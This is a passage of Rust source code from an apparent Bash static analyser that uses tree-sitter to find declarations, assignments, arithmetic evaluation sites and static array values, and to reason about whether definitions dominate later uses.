    if let Some((text, quoted)) = extract_token_text(node, source)
        .or_else(|| (node.kind() == "regex").then(|| (source_text(node, source), false)))
    {
        tokens.push(CommandToken {
            text,
            implicit_input_source: None,
            runtime_argument_domain: None,
            runtime_data: false,
            kind: CommandTokenKind::Arg,
            quoted,
            node_kind: node.kind().to_string(),
            span: span_for(node),
            command_substitutions: command_substitutions_for_expansion_node(node, source),
        });
        return;
    }

    if node.kind() == "test_operator"
        || node
            .parent()
            .is_some_and(|p| p.child_by_field_name("operator") == Some(node))
    {
        tokens.push(CommandToken {
            text: source_text(node, source),
            implicit_input_source: None,
            runtime_argument_domain: None,
            runtime_data: false,
            kind: CommandTokenKind::Arg,
            quoted: false,
            node_kind: node.kind().to_string(),
            span: span_for(node),
            command_substitutions: Vec::new(),
        });
        return;
    }

    for i in 0..node.child_count() {
        let Some(child) = child_at(node, i) else {
            continue;
        };

        append_test_expression_tokens(child, source, tokens);
    }
}

fn extract_declaration_commands(
    root: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> Vec<DeclarationCommandFact> {
    let mut declarations = Vec::new();

    walk(root, &mut |node| {
        if node.kind() == "declaration_command" {
            if is_nested_shell_substructure(node) {
                return;
            }

            declarations.push(parse_declaration_command(node, source, terminators));
        }
    });

    declarations
}

fn extract_assignment_commands(
    root: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> Vec<AssignmentCommandFact> {
    let mut assignments = Vec::new();

    walk(root, &mut |node| match node.kind() {
        "variable_assignments" => {
            if is_nested_shell_substructure(node) || find_ancestor_kind(node, "command").is_some() {
                return;
            }

            assignments.push(parse_assignment_command(node, source, terminators));
        }
        "variable_assignment" => {
            if is_nested_shell_substructure(node)
                || find_ancestor_kind(node, "command").is_some()
                || find_ancestor_kind(node, "declaration_command").is_some()
                || find_ancestor_kind(node, "variable_assignments").is_some()
            {
                return;
            }

            assignments.push(parse_assignment_command(node, source, terminators));
        }
        _ => {}
    });

    assignments
}

fn parse_declaration_command(
    node: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> DeclarationCommandFact {
    let mut kind = None;
    let mut options = Vec::new();
    let mut names = Vec::new();
    let mut assignments = Vec::new();
    let mut options_open = true;

    for i in 0..node.child_count() {
        let Some(child) = child_at(node, i) else {
            continue;
        };

        match child.kind() {
            "declare" => kind = Some(DeclarationCommandKind::Declare),
            "typeset" => kind = Some(DeclarationCommandKind::Typeset),
            "export" => kind = Some(DeclarationCommandKind::Export),
            "readonly" => kind = Some(DeclarationCommandKind::Readonly),
            "local" => kind = Some(DeclarationCommandKind::Local),
            "variable_name" => {
                options_open = false;
                names.push(source_text(child, source));
            }
            "variable_assignment" => {
                options_open = false;
                if let Some(assignment) = parse_variable_assignment(child, source) {
                    assignments.push(assignment);
                }
            }
            _ => {
                if let Some((text, _quoted)) = extract_token_text(child, source) {
                    if options_open
                        && text.starts_with('+')
                        && text.len() > 1
                        && matches!(
                            kind,
                            Some(
                                DeclarationCommandKind::Declare
                                    | DeclarationCommandKind::Typeset
                                    | DeclarationCommandKind::Local
                            )
                        )
                    {
                        options.push(text);
                        continue;
                    }
                    collect_state_builtin_argument(
                        text,
                        &mut options_open,
                        &mut options,
                        &mut names,
                    );
                }
            }
        }
    }

    DeclarationCommandFact {
        unconditional_current_shell: unconditional_current_shell(node, terminators),
        shell_scope_span: enclosing_shell_scope(node, terminators),
        conditional_execution: conditionally_executed_in_shell(node, terminators),
        kind: kind.expect("declaration_command should have a declaration keyword"),
        options,
        names,
        assignments,
        text: source_text(node, source),
        top_level_span: top_level_command_span(node),
        span: span_for(node),
    }
}

fn parse_assignment_command(
    node: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> AssignmentCommandFact {
    let mut assignments = Vec::new();

    for i in 0..node.child_count() {
        let Some(child) = child_at(node, i) else {
            continue;
        };

        match child.kind() {
            "variable_assignment" => {
                if let Some(assignment) = parse_variable_assignment(child, source) {
                    assignments.push(assignment);
                }
            }
            _ => {}
        }
    }

    if node.kind() == "variable_assignment" {
        if let Some(assignment) = parse_variable_assignment(node, source) {
            assignments.push(assignment);
        }
    }

    AssignmentCommandFact {
        unconditional_current_shell: unconditional_current_shell(node, terminators),
        shell_scope_span: enclosing_shell_scope(node, terminators),
        conditional_execution: conditionally_executed_in_shell(node, terminators),
        assignments,
        text: source_text(node, source),
        top_level_span: top_level_command_span(node),
        span: span_for(node),
    }
}

fn extract_unset_commands(
    root: Node<'_>,
    source: &[u8],
    terminators: &StatementTerminators,
) -> Vec<UnsetCommandFact> {
    let mut unsets = Vec::new();

    walk(root, &mut |node| {
        if node.kind() == "unset_command" {
            if is_nested_shell_substructure(node) {
                return;
            }

            unsets.push(parse_unset_command(node, source, terminators));
        }
    });

    unsets
}

fn extract_shell_evaluations(
    root: Node<'_>,
    source: &[u8],
    shell: ShellKind,
    terminators: &StatementTerminators,
) -> Vec<crate::ShellEvaluationSite> {
    use crate::{ShellEvaluationKind as K, ShellEvaluationSite};
    if !matches!(shell, ShellKind::Bash) {
        return Vec::new();
    }
    let mut sites = Vec::new();
    let declarations = extract_declaration_commands(root, source, terminators);
    walk(root, &mut |node| {
        if is_nested_shell_substructure(node) {
            return;
        }
        let mut add = |kind, value: Node<'_>, arithmetic_text: Option<String>| {
            let mut input = assignment_value_fact_from_node(value, source);
            if let Some(text) = arithmetic_text {
                input.text = text;
                input.node_kind = "arithmetic_expression".into();
            }
            let mut numeric_locals = Vec::new();
            let mut numeric_scope_span = None;
            if let Some(loop_node) = (node.kind() == "c_style_for_statement")
                .then_some(node)
                .or_else(|| find_ancestor_kind(node, "c_style_for_statement"))
                && let Some(init) = loop_node.child_by_field_name("initializer")
                && let (Some(name), Some(_)) = (
                    init.child_by_field_name("name"),
                    init.child_by_field_name("value"),
                )
                && name.kind() == "variable_name"
                && !(value.start_byte() == init.start_byte() && value.end_byte() == init.end_byte())
            {
                numeric_locals.push(source_text(name, source));
                numeric_scope_span = Some(span_for(loop_node));
            }
            let mut owner = node;
            while let Some(parent) = owner.parent() {
                if matches!(
                    parent.kind(),
                    "program"
                        | "list"
                        | "do_group"
                        | "subshell"
                        | "if_statement"
                        | "while_statement"
                        | "for_statement"
                        | "c_style_for_statement"
                ) || (parent.kind() == "compound_statement"
                    && !source_text(parent, source).starts_with("(("))
                {
                    break;
                }
                owner = parent;
            }
            sites.push(ShellEvaluationSite {
                kind,
                input,
                top_level_span: top_level_command_span(owner),
                shell_scope_span: enclosing_shell_scope(node, terminators),
                numeric_locals,
                numeric_scope_span,
                conditional_execution: conditionally_executed_in_shell(node, terminators),
            });
        };
        match node.kind() {
            "simple_expansion" | "expansion"
                if node
                    .named_child(0)
                    .is_some_and(|n| n.kind() == "variable_name")
                    && !all_children(node)
                        .iter()
                        .any(|c| matches!(c.kind(), ":=" | "=")) =>
            {
                add(
                    K::ParameterReference {
                        name: source_text(node.named_child(0).unwrap(), source),
                    },
                    node,
                    None,
                );
            }
            "expansion"
                if all_children(node)
                    .iter()
                    .any(|c| matches!(c.kind(), ":=" | "=")) =>
            {
                let indirect = all_children(node).iter().any(|c| c.kind() == "!");
                let target = node.named_child(0);
                let array_element = target.is_some_and(|n| n.kind() == "subscript");
                let name = (!indirect)
                    .then(|| {
                        target.and_then(|target| {
                            let name = if array_element {
                                target.child_by_field_name("name")?
                            } else {
                                target
                            };
                            (name.kind() == "variable_name").then(|| source_text(name, source))
                        })
                    })
                    .flatten();
                add(
                    K::ParameterAssignment {
                        name,
                        array_element,
                        if_null: all_children(node).iter().any(|c| c.kind() == ":="),
                    },
                    node,
                    None,
                );
            }
            "arithmetic_expansion" => {
                let text = source_text(node, source);
                let body = text
                    .strip_prefix("$((")
                    .and_then(|s| s.strip_suffix("))"))
                    .or_else(|| text.strip_prefix("$[").and_then(|s| s.strip_suffix(']')));
                if let Some(body) = body {
                    add(K::Arithmetic, node, Some(body.into()));
                } else if text.starts_with("$((") || text.starts_with("$[") {
                    add(K::UnresolvedArithmetic, node, None);
                }
            }
            "compound_statement" if source_text(node, source).starts_with("((") => {
                let text = source_text(node, source);
                if let Some(body) = text.strip_prefix("((").and_then(|s| s.strip_suffix("))")) {
                    add(K::Arithmetic, node, Some(body.into()));
                }
            }
            "c_style_for_statement" => {
                for field in ["initializer", "condition", "update"] {
                    if let Some(value) = node.child_by_field_name(field) {
                        add(K::Arithmetic, value, Some(source_text(value, source)));
                    }
                }
            }
            "subscript"
                if find_ancestor_kind(node, "arithmetic_expansion").is_none()
                    && !find_ancestor_kind(node, "compound_statement")
                        .is_some_and(|n| source_text(n, source).starts_with("((")) =>
            {
                if let (Some(name), Some(index)) = (
                    node.child_by_field_name("name"),
                    node.child_by_field_name("index"),
                ) {
                    add(
                        K::ArrayIndex {
                            name: source_text(name, source),
                        },
                        index,
                        Some(source_text(index, source)),
                    );
                }
            }
            "unset_command" => {
                let mut functions_only = false;
                let mut options = true;
                for value in state_builtin_words(node, source) {
                    let text = &value.text;
                    if options && text == "--" {
                        options = false;
                        continue;
                    }
                    if options && text.starts_with('-') {
                        functions_only |= text[1..].contains('f') || text[1..].contains('n');
                        continue;
                    }
                    options = false;
                    // Joined lexical words can span several AST children.
                    sites.push(ShellEvaluationSite {
                        kind: K::UnsetOperand { functions_only },
                        input: value,
                        top_level_span: top_level_command_span(node),
                        shell_scope_span: enclosing_shell_scope(node, terminators),
                        numeric_locals: Vec::new(),
                        numeric_scope_span: None,
                        conditional_execution: conditionally_executed_in_shell(node, terminators),
                    });
                }
            }
            "command"
                if node
                    .child_by_field_name("name")
                    .is_some_and(|n| source_text(n, source) == "let") =>
            {
                for value in all_children(node)
                    .into_iter()
                    .filter(|n| n.is_named() && n.kind() != "command_name")
                {
                    add(K::ArithmeticBuiltin, value, None);
                }
            }
            "declaration_command" => {
                let declaration = parse_declaration_command(node, source, terminators);
                if declaration
                    .options
                    .iter()
                    .any(|o| o.starts_with('-') && o[1..].contains('i'))
                {
                    for value in all_children(node)
                        .into_iter()
                        .filter(|n| n.kind() == "variable_assignment")
                    {
                        if let Some(rhs) = value.child_by_field_name("value") {
                            add(K::ArithmeticBuiltin, rhs, None);
                        }
                    }
                }
            }
            "variable_assignment"
                if node
                    .parent()
                    .is_none_or(|p| p.kind() != "declaration_command") =>
            {
                if let (Some(name), Some(rhs)) = (
                    node.child_by_field_name("name"),
                    node.child_by_field_name("value"),
                ) {
                    if name.kind() == "subscript"
                        && let (Some(array), Some(index)) = (
                            name.child_by_field_name("name"),
                            name.child_by_field_name("index"),
                        )
                    {
                        add(
                            K::ArrayElementAssignment {
                                name: source_text(array, source),
                                index: source_text(index, source),
                            },
                            rhs,
                            None,
                        );
                    }
                    let target = source_text(name, source);
                    let target = target.split('[').next().unwrap_or(&target);
                    let integer = declarations
                        .iter()
                        .rev()
                        .find(|d| {
                            d.span.start_byte < node.start_byte()
                                && d.shell_scope_span.as_ref().is_none_or(|s| {
                                    node.start_byte() >= s.start_byte
                                        && node.start_byte() < s.end_byte
                                })
                                && (d.names.iter().any(|n| n == target)
                                    || d.assignments.iter().any(|a| a.name == target))
                                && d.options.iter().any(|o| {
                                    (o.starts_with('-') || o.starts_with('+'))
                                        && o[1..].contains('i')
                                })
                                && (!d.conditional_execution
                                    || d.options
                                        .iter()
                                        .any(|o| o.starts_with('-') && o[1..].contains('i')))
                        })
                        .is_some_and(|d| {
                            d.options
                                .iter()
                                .any(|o| o.starts_with('-') && o[1..].contains('i'))
                        });
                    if integer {
                        add(K::ArithmeticBuiltin, rhs, None);
                    }
                }
            }
            _ => {}
        }
    });
    sites.sort_by_key(|s| s.input.span.start_byte);
    sites
}

/// Evaluate the bounded, decimal integer subset common to supported Bash
/// implementations. Return no value for state-dependent or unsupported syntax.
pub fn constant_arithmetic_word(text: &str) -> Option<i32> {
    if text.len() > 1024 || !text.starts_with("$((") || !text.ends_with("))") {
        return None;
    }
    fn value(node: Node<'_>, source: &[u8], depth: u8) -> Option<i32> {
        let depth = depth.checked_sub(1)?;
        let only_child = || {
            (node.named_child_count() == 1)
                .then(|| node.named_child(0))
                .flatten()
        };
        match node.kind() {
            "arithmetic_expansion" | "parenthesized_expression" => value(only_child()?, source, depth),
            "number" => {
                let literal = node.utf8_text(source).ok()?;
                if (literal.len() > 1 && literal.starts_with('0'))
                    || !literal.bytes().all(|byte| byte.is_ascii_digit())
                {
                    return None;
                }
                literal.parse().ok()
            }
            "unary_expression" => {
                let operand = value(only_child()?, source, depth)?;
                match node.child_by_field_name("operator")?.kind() {
                    "+" => Some(operand),
                    "-" => operand.checked_neg(),
                    _ => None,
                }
            }
            "binary_expression" => {
                let left = value(node.child_by_field_name("left")?, source, depth)?;
                let right = value(node.child_by_field_name("right")?, source, depth)?;
                match node.child_by_field_name("operator")?.kind() {
                    "+" => left.checked_add(right),
                    "-" => left.checked_sub(right),
                    "*" => left.checked_mul(right),
                    "/" => left.checked_div(right),
                    "%" => left.checked_rem(right),
                    _ => None,
                }
            }
            _ => None,
        }
    }
    let body = &text[3..text.len() - 2];
    if !body.bytes().all(|byte| {
        byte.is_ascii_digit()
            || matches!(
                byte,
                b' ' | b'\t' | b'\n' | b'(' | b')' | b'+' | b'-' | b'*' | b'/' | b'%'
            )
    }) {
        return None;
    }
    with_single_argument(text, |node, source| {
        if node.kind() != "arithmetic_expansion" {
            return None;
        }
        value(node, source, 32)
    })
}

/// Parse expression structure without evaluating its variables or commands.
pub fn parse_arithmetic_references(expression: &str) -> Option<Vec<crate::ArithmeticReference>> {
    use crate::ArithmeticReference as R;
    if expression.len() > 8192 {
        return None;
    }
    let source = format!("(( {expression} ))");
    let mut parser = Parser::new();
    parser
        .set_language(&language_for(ShellKind::Bash).ok()?)
        .ok()?;
    let tree = crate::word_boundary::parse(&mut parser, source.as_bytes()).ok()?;
    let root = tree.root_node();
    if root.has_error() || root.named_child_count() != 1 {
        // Some valid arithmetic expansion words (e.g. $(producer)0) are not
        // represented by the arithmetic grammar. Preserve a whole lexical word
        // through the ordinary Bash grammar; never interpret its bytes as a command.
        return with_single_argument(
            expression.trim_matches(|c: char| c.is_ascii_whitespace()),
            |node, source| {
                if node.kind() != "concatenation" {
                    return None;
                }
                let substitutions = command_substitutions_for_expansion_node(node, source);
                if substitutions.is_empty() {
                    return None;
                }
                let (text, quoted) = extract_token_text(node, source)?;
                Some(vec![R::ExpandedWord {
                    text,
                    quoted,
                    node_kind: node.kind().into(),
                }])
            },
        );
    }
    let expression_node = root.named_child(0)?;
    if expression_node.kind() != "compound_statement" || expression_node.end_byte() != source.len()
    {
        return None;
    }
    fn collect(node: Node<'_>, source: &[u8], budget: &mut usize) -> Vec<R> {
        if *budget == 0 {
            return vec![R::Unsupported("arithmetic syntax budget exceeded".into())];
        }
        *budget -= 1;
        match node.kind() {
            "number" => Vec::new(),
            "word" | "variable_name" => {
                let text = source_text(node, source);
                if text.as_bytes().first().is_some_and(u8::is_ascii_digit)
                    && text
                        .chars()
                        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '#' | '@' | '_'))
                {
                    Vec::new()
                } else if !text.is_empty()
                    && text.chars().enumerate().all(|(i, c)| {
                        c.is_ascii_alphabetic() || c == '_' || (i > 0 && c.is_ascii_digit())
                    })
                {
                    vec![R::Variable(text)]
                } else {
                    vec![R::Unsupported(text)]
                }
            }
            "subscript" => match (
                node.child_by_field_name("name"),
                node.child_by_field_name("index"),
            ) {
                (Some(name), Some(index)) => vec![R::Array {
                    name: source_text(name, source),
                    index: source_text(index, source),
                    read_value: true,
                }],
                _ => vec![R::Unsupported(source_text(node, source))],
            },
            "command_substitution" => {
                let text = source_text(node, source);
                if let Some(inner) = text.strip_prefix("$((").and_then(|s| s.strip_suffix("))")) {
                    return vec![R::ArithmeticExpansion(inner.into())];
                }
                match command_substitution_body_text(&text) {
                    Some(body_text) => {
                        vec![R::CommandSubstitution(crate::CommandSubstitutionFact {
                            text,
                            body_text,
                            span: span_for(node),
                        })]
                    }
                    _ => vec![R::Unsupported(text)],
                }
            }
            "variable_assignment" => {
                let Some(name) = node.child_by_field_name("name") else {
                    return vec![R::Unsupported(source_text(node, source))];
                };
                let value = node
                    .child_by_field_name("value")
                    .map(|v| collect(v, source, budget))
                    .unwrap_or_default();
                let reads_previous = source_text(node, source)
                    .get(name.end_byte() - node.start_byte()..)
                    .is_some_and(|s| !s.starts_with('='));
                if name.kind() == "subscript" {
                    let mut target = collect(name, source, budget);
                    if let Some(R::Array { read_value, .. }) = target.first_mut() {
                        *read_value = reads_previous;
                    }
                    target.extend(value);
                    target
                } else {
                    vec![R::Assignment {
                        name: source_text(name, source),
                        reads_previous,
                        value,
                    }]
                }
            }
            "binary_expression"
                if node.child_by_field_name("operator").is_some_and(|op| {
                    matches!(
                        source_text(op, source).as_str(),
                        "=" | "+=" | "-=" | "*=" | "/=" | "%=" | "<<=" | ">>=" | "&=" | "^=" | "|="
                    )
                }) =>
            {
                let (Some(left), Some(right)) = (
                    node.child_by_field_name("left"),
                    node.child_by_field_name("right"),
                ) else {
                    return vec![R::Unsupported(source_text(node, source))];
                };
                let reads_previous = node
                    .child_by_field_name("operator")
                    .is_some_and(|op| source_text(op, source) != "=");
                let value = collect(right, source, budget);
                if left.kind() == "subscript" {
                    let mut target = collect(left, source, budget);
                    if let Some(R::Array { read_value, .. }) = target.first_mut() {
                        *read_value = reads_previous;
                    }
                    target.extend(value);
                    target
                } else {
                    vec![R::Assignment {
                        name: source_text(left, source),
                        reads_previous,
                        value,
                    }]
                }
            }
            "unary_expression" | "postfix_expression"
                if all_children(node)
                    .iter()
                    .any(|n| matches!(source_text(*n, source).as_str(), "++" | "--")) =>
            {
                let Some(target) = all_children(node).into_iter().find(|n| n.is_named()) else {
                    return vec![R::Unsupported(source_text(node, source))];
                };
                if target.kind() == "subscript" {
                    let mut result = collect(target, source, budget);
                    if let Some(R::Array { name, index, .. }) = result.first() {
                        result.push(R::Array {
                            name: name.clone(),
                            index: index.clone(),
                            read_value: false,
                        });
                    }
                    result
                } else {
                    vec![R::Assignment {
                        name: source_text(target, source),
                        reads_previous: true,
                        value: Vec::new(),
                    }]
                }
            }
            "arithmetic_expansion" => {
                let text = source_text(node, source);
                match text.strip_prefix("$((").and_then(|s| s.strip_suffix("))")) {
                    Some(inner) => vec![R::ArithmeticExpansion(inner.into())],
                    None => vec![R::Unsupported(text)],
                }
            }
            "simple_expansion" | "expansion" | "string" | "raw_string" | "ansi_c_string"
            | "concatenation" => {
                let (text, quoted) = extract_token_text(node, source)
                    .unwrap_or_else(|| (source_text(node, source), false));
                vec![R::ExpandedWord {
                    text,
                    quoted,
                    node_kind: node.kind().into(),
                }]
            }
            "binary_expression"
                if node
                    .child_by_field_name("operator")
                    .is_some_and(|op| matches!(source_text(op, source).as_str(), "&&" | "||")) =>
            {
                let mut result = node
                    .child_by_field_name("left")
                    .map(|n| collect(n, source, budget))
                    .unwrap_or_default();
                if let Some(right) = node.child_by_field_name("right") {
                    result.push(R::Optional(collect(right, source, budget)));
                }
                result
            }
            "ternary_expression" => {
                let mut children = all_children(node).into_iter().filter(|c| c.is_named());
                let mut result = children
                    .next()
                    .map(|c| collect(c, source, budget))
                    .unwrap_or_default();
                result.extend(children.map(|c| R::Optional(collect(c, source, budget))));
                result
            }
            "compound_statement"
            | "binary_expression"
            | "unary_expression"
            | "postfix_expression"
            | "parenthesized_expression" => all_children(node)
                .into_iter()
                .filter(|c| c.is_named())
                .flat_map(|c| collect(c, source, budget))
                .collect(),
            _ => vec![R::Unsupported(source_text(node, source))],
        }
    }
    Some(collect(expression_node, source.as_bytes(), &mut 512))
}

pub fn static_array_values(text: &str) -> Option<Vec<String>> {
    if text.len() > 8192 {
        return None;
    }
    let source = format!("__array__={text}");
    let mut parser = Parser::new();
    parser
        .set_language(&language_for(ShellKind::Bash).ok()?)
        .ok()?;
    let tree = crate::word_boundary::parse(&mut parser, source.as_bytes()).ok()?;
    let root = tree.root_node();
    if root.has_error() || root.named_child_count() != 1 {
        return None;
    }
    let array = root.named_child(0)?.child_by_field_name("value")?;
    if array.kind() != "array" || array.end_byte() != source.len() {
        return None;
    }
    all_children(array)
        .into_iter()
        .filter(|n| n.is_named())
        .map(|value| decode_static_word_node(value, source.as_bytes()))
        .collect()
}

/// Decode static array values without treating explicit keys as value text.
pub fn static_array_entry_values(text: &str) -> Option<Vec<String>> {
    if text.len() > 8192 {
        return None;
    }
    let source = format!("__array__={text}");
    let mut parser = Parser::new();
    parser
        .set_language(&language_for(ShellKind::Bash).ok()?)
        .ok()?;
    let tree = crate::word_boundary::parse(&mut parser, source.as_bytes()).ok()?;
    let root = tree.root_node();
    if root.has_error() || root.named_child_count() != 1 {
        return None;
    }
    let array = root.named_child(0)?.child_by_field_name("value")?;
    if array.kind() != "array" || array.end_byte() != source.len() {
        return None;
    }
    all_children(array)
        .into_iter()
        .filter(|n| n.is_named())
        .map(|element| {
            let children = all_children(element);
            if element.kind() != "concatenation"
                || children
                    .first()
                    .is_none_or(|c| source_text(*c, source.as_bytes()) != "[")
            {
                return decode_static_word_node(element, source.as_bytes());
            }
            let close = children
                .iter()
                .position(|c| c.kind() == "word" && source_text(*c, source.as_bytes()) == "]")?;
            let next = children.get(close + 1)?;
            if next.start_byte() != children[close].end_byte()
                || !source_text(*next, source.as_bytes()).starts_with('=')
            {
                return None;
            }
            if children[1..close]
                .iter()
                .any(|c| decode_static_word_node(*c, source.as_bytes()).is_none())
            {
                return None;
            }
            let rhs = &source[next.start_byte() + 1..element.end_byte()];
            let value_source = format!("__value__={rhs}");
            let value_tree =
                crate::word_boundary::parse(&mut parser, value_source.as_bytes()).ok()?;
            let r = value_tree.root_node();
            if r.has_error() || r.named_child_count() != 1 {
                return None;
            }
            let assignment = r.named_child(0)?;
            if assignment.end_byte() != value_source.len() {
                return None;
            }
            assignment
                .child_by_field_name("value")
                .map(|v| decode_static_word_node(v, value_source.as_bytes()))
                .unwrap_or_else(|| Some(String::new()))
        })
        .collect()
}

pub fn array_assignment_entries(text: &str) -> Option<Vec<(Option<String>, AssignmentValueFact)>> {
    if text.len() > 8192 {
        return None;
    }
    let source = format!("__array__={text}");
    let mut parser = Parser::new();
    parser
        .set_language(&language_for(ShellKind::Bash).ok()?)
        .ok()?;
    let tree = crate::word_boundary::parse(&mut parser, source.as_bytes()).ok()?;
    let root = tree.root_node();
    if root.has_error() || root.named_child_count() != 1 {
        return None;
    }
    let array = root.named_child(0)?.child_by_field_name("value")?;
    if array.kind() != "array"
        || array.end_byte() != source.len()
        || array.named_child_count() > 256
    {
        return None;
    }
    all_children(array)
        .into_iter()
        .filter(|n| n.is_named() && n.kind() != "comment")
        .map(|element| {
            let spelling = source_text(element, source.as_bytes());
            if !spelling.starts_with('[') {
                return Some((
                    None,
                    assignment_value_fact_from_node(element, source.as_bytes()),
                ));
            }
            let children = all_children(element);
            let close = children
                .iter()
                .position(|c| c.kind() == "word" && source_text(*c, source.as_bytes()) == "]")?;
            let next = children.get(close + 1)?;
            if next.start_byte() != children[close].end_byte()
                || !source_text(*next, source.as_bytes()).starts_with('=')
            {
                return None;
            }
            let key = source[element.start_byte() + 1..children[close].start_byte()].to_owned();
            let rhs = &source[next.start_byte() + 1..element.end_byte()];
            let value_source = format!("__value__={rhs}");
            let value_tree =
                crate::word_boundary::parse(&mut parser, value_source.as_bytes()).ok()?;
            let r = value_tree.root_node();
            if r.has_error() || r.named_child_count() != 1 {
                return None;
            }
            let assignment = r.named_child(0)?;
            if assignment.end_byte() != value_source.len() {
                return None;
            }
            let value = assignment
                .child_by_field_name("value")
                .map(|v| assignment_value_fact_from_node(v, value_source.as_bytes()))
                .unwrap_or(AssignmentValueFact {
                    text: String::new(),
                    quoted: false,
                    node_kind: "empty".into(),
                    span: span_for(assignment),
                    command_substitutions: Vec::new(),
                });
            Some((Some(key), value))
        })
        .collect()
}

/// Syntax evidence that every completing case arm assigns the requested name.
pub fn exhaustive_case_assignment_values(
    source: &str,
    name: &str,
    before: usize,
) -> Option<(SourceSpan, Vec<AssignmentValueFact>)> {
    if source.len() > 65536 || !source.contains("case") {
        return None;
    }
    let mut parser = Parser::new();
    parser
        .set_language(&language_for(ShellKind::Bash).ok()?)
        .ok()?;
    let tree = parse_with_descriptor_ownership(&mut parser, source, &[]).ok()?;
    if tree.tree.root_node().has_error() {
        return None;
    }
    let bytes = source.as_bytes();
    let mut result = None;
    let terminators = &StatementTerminators::collect(tree.tree.root_node());
    walk(tree.tree.root_node(), &mut |node| {
        if node.kind() != "case_statement"
            || node.end_byte() > before
            || is_nested_shell_substructure(node)
            || conditionally_executed_in_shell(node, terminators)
            || enclosing_shell_scope(node, terminators).is_some_and(|s| before >= s.end_byte)
        {
            return;
        }
        let arms: Vec<_> = all_children(node)
            .into_iter()
            .filter(|n| n.kind() == "case_item")
            .collect();
        if !arms.iter().any(|n| {
            n.child_by_field_name("value")
                .is_some_and(|v| source_text(v, bytes) == "*")
        }) {
            return;
        }
        let values: Option<Vec<_>> = arms
            .iter()
            .map(|arm| {
                all_children(*arm)
                    .into_iter()
                    .filter(|n| n.kind() == "variable_assignment")
                    .filter_map(|n| parse_variable_assignment(n, bytes))
                    .filter(|a| a.name == name)
                    .last()
                    .filter(|a| a.operator == crate::AssignmentOperator::Assign)
                    .map(|a| a.value)
            })
            .collect();
        if let Some(values) = values
            && !values.is_empty()
            && result
                .as_ref()
                .is_none_or(|(span, _): &(SourceSpan, Vec<AssignmentValueFact>)| {
                    node.end_byte() > span.end_byte
                })
        {
            result = Some((span_for(node), values));
        }
    });
    result
}

/// A direct assignment statement dominates later positions in its own list.
/// Whether reaching this use requires a successful status from the earlier command.
pub fn command_success_required_before(source: &str, definition: usize, use_start: usize) -> bool {
    if source.len() > 65536 || definition >= use_start || use_start >= source.len() {
        return false;
    }
    let mut parser = Parser::new();
    let Ok(language) = language_for(ShellKind::Bash) else {
        return false;
    };
    if parser.set_language(&language).is_err() {
        return false;
    }
    let Ok(tree) = parse_with_descriptor_ownership(&mut parser, source, &[]) else {
        return false;
    };
    let root = tree.tree.root_node();
    if root.has_error() {
        return false;
    }
    let Some(mut producer) = root.descendant_for_byte_range(definition, definition) else {
        return false;
    };
    while let Some(parent) = producer.parent() {
        if matches!(
            parent.kind(),
            "while_statement" | "for_statement" | "c_style_for_statement"
        ) {
            return false;
        }
        producer = parent;
    }
    fn implies(node: Node<'_>, definition: usize, success: bool, source: &[u8], depth: u8) -> bool {
        if depth == 0 {
            return false;
        }
        if node.kind() == "command" {
            return success && node.start_byte() == definition;
        }
        let children = named_children_of_kind(node, None);
        match node.kind() {
            "redirected_statement" => children
                .iter()
                .find(|c| c.kind() == "command")
                .is_some_and(|c| implies(*c, definition, success, source, depth - 1)),
            "negated_command" => children
                .first()
                .is_some_and(|c| implies(*c, definition, !success, source, depth - 1)),
            "list" if children.len() == 2 => {
                let op = &source[children[0].end_byte()..children[1].start_byte()];
                let op = std::str::from_utf8(op).unwrap_or("").trim();
                if (op == "&&" && success) || (op == "||" && !success) {
                    children
                        .iter()
                        .any(|c| implies(*c, definition, success, source, depth - 1))
                } else {
                    false
                }
            }
            _ => false,
        }
    }
    let mut node = root.descendant_for_byte_range(use_start, use_start);
    while let Some(current) = node {
        if let Some(parent) = current.parent() {
            let children = named_children_of_kind(parent, None);
            if parent.kind() == "list"
                && children.len() == 2
                && use_start >= children[1].start_byte()
            {
                let op = source[children[0].end_byte()..children[1].start_byte()].trim();
                if matches!(op, "&&" | "||")
                    && implies(children[0], definition, op == "&&", source.as_bytes(), 32)
                {
                    return true;
                }
            }
            if matches!(parent.kind(), "if_statement" | "elif_clause") {
                let all = all_children(parent);
                if let Some(then) = all.iter().find(|c| c.kind() == "then") {
                    let condition = children
                        .iter()
                        .rev()
                        .find(|c| c.end_byte() <= then.start_byte() && c.kind() != "comment");
                    let boundary = all.iter().find(|c| {
                        matches!(c.kind(), "elif_clause" | "else_clause" | "fi")
                            && c.start_byte() >= then.end_byte()
                    });
                    if use_start >= then.end_byte()
                        && boundary.is_none_or(|c| use_start < c.start_byte())
                        && condition
                            .is_some_and(|c| implies(*c, definition, true, source.as_bytes(), 32))
                    {
                        return true;
                    }
                }
            }
            if matches!(
                parent.kind(),
                "subshell"
                    | "command_substitution"
                    | "process_substitution"
                    | "function_definition"
            ) {
                break;
            }
        }
        node = current.parent();
    }
    false
}

pub fn assignment_dominates_use(source: &str, definition: usize, use_start: usize) -> bool {
    if source.len() > 65536 || definition >= use_start || use_start >= source.len() {
        return false;
    }
    let mut parser = Parser::new();
    if parser
        .set_language(&match language_for(ShellKind::Bash) {
            Ok(l) => l,
            Err(_) => return false,
        })
        .is_err()
    {
        return false;
    }
    let Ok(tree) = parse_with_descriptor_ownership(&mut parser, source, &[]) else {
        return false;
    };
    let root = tree.tree.root_node();
    if root.has_error() {
        return false;
    }
    let mut node = root.descendant_for_byte_range(definition, definition);
    while let Some(current) = node {
        if matches!(
            current.kind(),
            "variable_assignment" | "declaration_command"
        ) && current.start_byte() == definition
            && let Some(parent) = current.parent()
            && use_start >= current.end_byte()
            && use_start < parent.end_byte()
            && !is_nested_shell_substructure(current)
        {
            if matches!(parent.kind(), "program" | "compound_statement" | "do_group") {
                return true;
            }
            if matches!(
                parent.kind(),
                "if_statement" | "elif_clause" | "else_clause"
            ) {
                let mut cursor = parent.walk();
                let mut arm_started = false;
                for child in parent.children(&mut cursor) {
                    if matches!(child.kind(), "then" | "else")
                        && child.end_byte() <= current.start_byte()
                    {
                        arm_started = true;
                    }
                    if matches!(child.kind(), "elif_clause" | "else_clause" | "fi")
                        && child.start_byte() >= current.end_byte()
                    {
                        return arm_started && use_start < child.start_byte();
                    }
                }
                return arm_started;
            }
        }
        node = current.parent();
    }
